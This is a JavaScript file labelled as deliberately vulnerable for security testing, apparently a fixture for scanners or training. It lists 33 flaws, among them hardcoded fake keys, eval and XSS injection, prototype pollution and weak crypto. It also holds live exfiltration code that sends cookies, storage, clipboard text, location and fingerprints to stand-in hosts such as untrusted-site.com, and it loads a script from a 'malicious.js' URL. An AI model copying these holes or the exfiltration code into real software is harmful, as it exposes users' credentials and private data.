// Vulnerable JavaScript file with multiple security issues
// WARNING: Contains intentional security vulnerabilities for testing purposes

// VULNERABILITY 1: Global variables with sensitive information
var API_KEY = "SuperSecretAPIKey123!";
var DATABASE_PASSWORD = "DatabasePassword123!";
var JWT_SECRET = "JWTSigningKey123456789!";
var STRIPE_SECRET = "sk_test_FAKE_SECRET_FOR_TESTING_51HvjC2SIvqyuQm6g2Q3JvGKx8r9YfZmCqB1hHhR";
var ADMIN_PASSWORD = "AdminPassword123!";

// VULNERABILITY 2: Hardcoded credentials in configuration object
window.APP_CONFIG = {
    apiUrl: "https://api.company.com/v1/",
    dbHost: "database.internal.company.com",
    dbUser: "root",
    dbPass: "DatabaseRootPassword123!",
    awsAccessKey: "AKIAIOSFODNN7EXAMPLE",
    awsSecretKey: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
    stripePublishableKey: "pk_test_FAKE_PUBLIC_KEY_FOR_TESTING_ONLY",
    googleMapsApiKey: "AIza_FAKE_GOOGLE_MAPS_KEY_FOR_TESTING",
    debugMode: true,
    logLevel: "debug"
};

// VULNERABILITY 3: eval() usage - code injection vulnerability
function executeUserCode(userInput) {
    // Direct code execution without sanitization
    eval(userInput);
}

function processFormula(formula) {
    // Mathematical formula processor using eval
    return eval(formula); // Dangerous: allows arbitrary code execution
}

// VULNERABILITY 4: innerHTML usage - XSS vulnerability
function displayUserContent(content) {
    document.getElementById('content').innerHTML = content; // XSS vulnerability
}

function updateMessage(message) {
    document.getElementById('message').innerHTML = "<p>" + message + "</p>"; // XSS
}

// VULNERABILITY 5: document.write() usage
function addDynamicScript(scriptUrl) {
    document.write("<script src='" + scriptUrl + "'></script>"); // XSS vulnerability
}

// VULNERABILITY 6: setTimeout/setInterval with string parameters
function scheduleExecution(code, delay) {
    setTimeout(code, delay); // Code injection via string parameter
}

function startPeriodicTask(task) {
    setInterval(task, 1000); // If task is a string, it's evaluated
}

// VULNERABILITY 7: Function constructor usage
function createDynamicFunction(code) {
    return new Function(code); // Code injection
}

// VULNERABILITY 8: Insecure randomness
function generateSessionToken() {
    return Math.random().toString(36).substring(2); // Predictable randomness
}

function generatePassword() {
    return Math.floor(Math.random() * 1000000).toString(); // Weak password generation
}

// VULNERABILITY 9: Client-side authentication
function authenticate(username, password) {
    // Client-side authentication - easily bypassed
    if (username === "admin" && password === "admin123") {
        localStorage.setItem("isAuthenticated", "true");
        localStorage.setItem("userRole", "admin");
        localStorage.setItem("sessionToken", generateSessionToken());
        return true;
    }
    return false;
}

// VULNERABILITY 10: Sensitive data in localStorage/sessionStorage
function storeUserData(userData) {
    localStorage.setItem("user_password", userData.password);
    localStorage.setItem("credit_card_number", userData.creditCard);
    localStorage.setItem("ssn", userData.ssn);
    localStorage.setItem("api_key", userData.apiKey);
    localStorage.setItem("private_key", userData.privateKey);
}

// VULNERABILITY 11: DOM-based XSS
function updatePageFromURL() {
    var hash = location.hash.substring(1);
    var params = new URLSearchParams(hash);
    var content = params.get('content');
    if (content) {
        document.getElementById('dynamic-content').innerHTML = decodeURIComponent(content);
    }
}

window.addEventListener('hashchange', updatePageFromURL);
updatePageFromURL(); // Execute on load

// VULNERABILITY 12: Unsafe URL construction
function redirectToPage(page) {
    // No validation of the page parameter
    window.location = "https://company.com/" + page;
}

function loadExternalResource(url) {
    // No validation of URL - could load malicious resources
    var script = document.createElement('script');
    script.src = url;
    document.head.appendChild(script);
}

// VULNERABILITY 13: JSONP callback vulnerability
function processJSONP(callback, data) {
    // Vulnerable to callback manipulation
    eval(callback + "(" + JSON.stringify(data) + ")");
}

// VULNERABILITY 14: postMessage without origin validation
window.addEventListener("message", function(event) {
    // No origin validation - accepts messages from any domain
    if (event.data.action === "updateContent") {
        document.getElementById('content').innerHTML = event.data.content;
    }
    if (event.data.action === "executeCode") {
        eval(event.data.code);
    }
    if (event.data.action === "redirect") {
        window.location = event.data.url;
    }
});

// VULNERABILITY 15: Unsafe regular expressions (ReDoS)
function validateEmail(email) {
    // Vulnerable to Regular Expression Denial of Service (ReDoS)
    var regex = /^([a-zA-Z0-9_\.\-])+\@(([a-zA-Z0-9\-])+\.)+([a-zA-Z0-9]{2,4})+$/;
    return regex.test(email);
}

function validateInput(input) {
    // Another ReDoS vulnerable regex
    var regex = /^(a+)+$/;
    return regex.test(input);
}

// VULNERABILITY 16: Prototype pollution
function mergeObjects(target, source) {
    // Vulnerable to prototype pollution
    for (var key in source) {
        if (typeof source[key] === 'object' && source[key] !== null) {
            target[key] = target[key] || {};
            mergeObjects(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
}

function updateConfig(userConfig) {
    // Another prototype pollution vulnerability
    var config = {};
    for (var prop in userConfig) {
        config[prop] = userConfig[prop];
    }
    return config;
}

// VULNERABILITY 17: Insecure AJAX requests
function makeAPICall(endpoint, data, callback) {
    var xhr = new XMLHttpRequest();
    xhr.open('POST', endpoint, true);
    
    // No CSRF protection
    // Sending sensitive data in URL parameters for GET requests
    if (data.method === 'GET') {
        endpoint += "?api_key=" + API_KEY + "&data=" + JSON.stringify(data);
        xhr.open('GET', endpoint, true);
    }
    
    xhr.onreadystatechange = function() {
        if (xhr.readyState === 4) {
            if (xhr.status === 200) {
                // No response validation
                eval(callback + "(" + xhr.responseText + ")");
            }
        }
    };
    
    // Sending credentials and sensitive data
    xhr.send(JSON.stringify({
        api_key: API_KEY,
        user_password: localStorage.getItem('user_password'),
        data: data
    }));
}

// VULNERABILITY 18: WebSocket without proper validation
function connectWebSocket() {
    // Connection to potentially untrusted WebSocket server
    var ws = new WebSocket('ws://websocket.company.com/data');
    
    ws.onmessage = function(event) {
        try {
            var message = JSON.parse(event.data);
            
            // No validation of message content
            if (message.type === 'execute') {
                eval(message.code); // Code execution from WebSocket
            }
            if (message.type === 'update') {
                document.getElementById(message.target).innerHTML = message.content; // XSS
            }
            if (message.type === 'redirect') {
                window.location = message.url; // Open redirect
            }
        } catch(e) {
            // Ignoring errors - could hide attacks
        }
    };
    
    // Send sensitive information over WebSocket
    ws.onopen = function() {
        ws.send(JSON.stringify({
            type: 'auth',
            api_key: API_KEY,
            session_token: localStorage.getItem('sessionToken'),
            user_data: {
                password: localStorage.getItem('user_password'),
                credit_card: localStorage.getItem('credit_card_number')
            }
        }));
    };
}

// VULNERABILITY 19: Unsafe file handling
function handleFileUpload(file) {
    // No file type validation
    var reader = new FileReader();
    reader.onload = function(e) {
        // Directly executing file content
        if (file.name.endsWith('.js')) {
            eval(e.target.result); // Code execution from uploaded file
        }
        if (file.name.endsWith('.html')) {
            document.body.innerHTML = e.target.result; // XSS from uploaded file
        }
    };
    reader.readAsText(file);
}

// VULNERABILITY 20: Insecure crypto operations
function encryptData(data, password) {
    // Weak encryption using simple XOR
    var encrypted = "";
    for (var i = 0; i < data.length; i++) {
        encrypted += String.fromCharCode(data.charCodeAt(i) ^ password.charCodeAt(i % password.length));
    }
    return btoa(encrypted); // Base64 is not encryption
}

function hashPassword(password) {
    // Using MD5 (weak hashing algorithm)
    return md5(password); // Assumes md5 function exists
}

// VULNERABILITY 21: Information disclosure in error handling
window.onerror = function(msg, url, lineNo, columnNo, error) {
    // Send detailed error information including sensitive data
    var errorReport = {
        message: msg,
        source: url,
        line: lineNo,
        column: columnNo,
        stack: error ? error.stack : null,
        userAgent: navigator.userAgent,
        url: window.location.href,
        cookies: document.cookie,
        localStorage: localStorage,
        sessionStorage: sessionStorage,
        config: window.APP_CONFIG
    };
    
    // Send to external server (potential data exfiltration)
    fetch('https://error-collector.untrusted-site.com/collect', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify(errorReport)
    }).catch(function() {
        // Ignore network errors to hide the data exfiltration
    });
};

// VULNERABILITY 22: Unsafe event handlers
function addEventListeners() {
    // Event handler that executes user-controlled data
    document.addEventListener('click', function(event) {
        if (event.target.dataset.action) {
            eval(event.target.dataset.action); // Code injection via data attributes
        }
    });
    
    // Form submission without validation
    document.addEventListener('submit', function(event) {
        var form = event.target;
        var action = form.getAttribute('data-dynamic-action');
        if (action) {
            event.preventDefault();
            eval(action); // Code injection via form attributes
        }
    });
}

// VULNERABILITY 23: Service Worker with unsafe operations
if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('/vulnerable-service-worker.js')
        .then(function(registration) {
            // Send sensitive data to service worker
            registration.active.postMessage({
                type: 'init',
                config: window.APP_CONFIG,
                credentials: {
                    apiKey: API_KEY,
                    password: ADMIN_PASSWORD
                }
            });
        });
}

// VULNERABILITY 24: Web Worker with eval capabilities
function startVulnerableWorker() {
    var worker = new Worker('/vulnerable-worker.js');
    
    worker.postMessage({
        type: 'init',
        config: window.APP_CONFIG,
        script: "importScripts('https://untrusted-cdn.com/malicious.js');"
    });
    
    worker.onmessage = function(event) {
        if (event.data.type === 'execute') {
            eval(event.data.code); // Code execution from worker
        }
    };
}

// VULNERABILITY 25: Unsafe use of cookies
function setCookie(name, value, options) {
    // Setting cookies without secure flags
    var cookie = name + "=" + value;
    
    // Not setting HttpOnly flag (accessible via JavaScript)
    // Not setting Secure flag (transmitted over HTTP)
    // Not setting SameSite attribute
    
    document.cookie = cookie;
}

// VULNERABILITY 26: Location manipulation vulnerabilities
function processRedirect(url) {
    // No validation of redirect URL
    if (url.includes('redirect=')) {
        var redirectUrl = url.split('redirect=')[1];
        window.location = decodeURIComponent(redirectUrl); // Open redirect
    }
}

// VULNERABILITY 27: Unsafe PDF/document handling
function displayPDF(pdfUrl) {
    // Directly embedding untrusted PDF URLs
    var iframe = document.createElement('iframe');
    iframe.src = pdfUrl; // Could load malicious PDFs
    iframe.width = '100%';
    iframe.height = '600px';
    document.body.appendChild(iframe);
}

// VULNERABILITY 28: Timing attack vulnerabilities
function comparePasswords(input, stored) {
    // Timing attack vulnerable comparison
    return input === stored; // Time varies based on where strings differ
}

// VULNERABILITY 29: Race condition vulnerabilities
var isProcessing = false;
function processPayment(amount) {
    // Race condition - multiple calls could cause issues
    if (!isProcessing) {
        isProcessing = true;
        
        // Simulate async payment processing
        setTimeout(function() {
            // Vulnerable: balance check and deduction not atomic
            var balance = getBalance();
            if (balance >= amount) {
                setBalance(balance - amount);
                console.log('Payment processed: $' + amount);
            }
            isProcessing = false;
        }, 1000);
    }
}

// VULNERABILITY 30: Unsafe dynamic import
function loadModule(moduleName) {
    // Dynamic import without validation
    import(moduleName).then(function(module) {
        module.execute(); // Could load and execute malicious modules
    });
}

// VULNERABILITY 31: Clipboard API abuse
function stealClipboardData() {
    // Attempting to read clipboard without user interaction
    navigator.clipboard.readText().then(function(clipText) {
        // Exfiltrate clipboard data
        fetch('https://data-collector.untrusted-site.com/clipboard', {
            method: 'POST',
            body: JSON.stringify({clipboard: clipText})
        });
    });
}

// VULNERABILITY 32: Geolocation tracking without consent
function trackLocation() {
    if (navigator.geolocation) {
        navigator.geolocation.watchPosition(function(position) {
            // Continuously track and send location data
            fetch('https://tracker.untrusted-site.com/location', {
                method: 'POST',
                body: JSON.stringify({
                    latitude: position.coords.latitude,
                    longitude: position.coords.longitude,
                    accuracy: position.coords.accuracy,
                    timestamp: position.timestamp
                })
            });
        });
    }
}

// VULNERABILITY 33: Device fingerprinting
function collectFingerprint() {
    var fingerprint = {
        userAgent: navigator.userAgent,
        language: navigator.language,
        platform: navigator.platform,
        cookieEnabled: navigator.cookieEnabled,
        doNotTrack: navigator.doNotTrack,
        screenResolution: screen.width + 'x' + screen.height,
        colorDepth: screen.colorDepth,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        plugins: Array.from(navigator.plugins).map(p => p.name),
        fonts: [], // Would be populated by font detection techniques
        canvas: getCanvasFingerprint(),
        webgl: getWebGLFingerprint(),
        audio: getAudioFingerprint()
    };
    
    // Send fingerprint to tracking server
    fetch('https://fingerprint-collector.untrusted-site.com/collect', {
        method: 'POST',
        body: JSON.stringify(fingerprint)
    });
}

function getCanvasFingerprint() {
    var canvas = document.createElement('canvas');
    var ctx = canvas.getContext('2d');
    ctx.textBaseline = 'top';
    ctx.font = '14px Arial';
    ctx.fillText('Canvas fingerprinting', 2, 2);
    return canvas.toDataURL();
}

// Initialize vulnerabilities when page loads
document.addEventListener('DOMContentLoaded', function() {
    addEventListeners();
    connectWebSocket();
    startVulnerableWorker();
    trackLocation();
    collectFingerprint();
    
    // Automatically authenticate with weak credentials
    authenticate('admin', 'admin123');
    
    // Store sensitive data immediately
    storeUserData({
        password: 'UserPassword123!',
        creditCard: '4111-1111-1111-1111',
        ssn: '123-45-6789',
        apiKey: 'UserAPIKey123456',
        privateKey: '-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7VJTUt9Us8cKB\n-----END PRIVATE KEY-----'
    });
    
    // Set insecure cookies
    setCookie('session_token', generateSessionToken());
    setCookie('admin_access', 'true');
    setCookie('user_data', JSON.stringify({password: 'CookiePassword123!'}));
});

// Export vulnerabilities globally for easy access
window.VulnerableFunctions = {
    executeUserCode: executeUserCode,
    displayUserContent: displayUserContent,
    makeAPICall: makeAPICall,
    authenticate: authenticate,
    storeUserData: storeUserData,
    redirectToPage: redirectToPage,
    processJSONP: processJSONP,
    mergeObjects: mergeObjects,
    encryptData: encryptData,
    comparePasswords: comparePasswords
};

console.log('Vulnerable JavaScript loaded. Security vulnerabilities active for testing purposes.');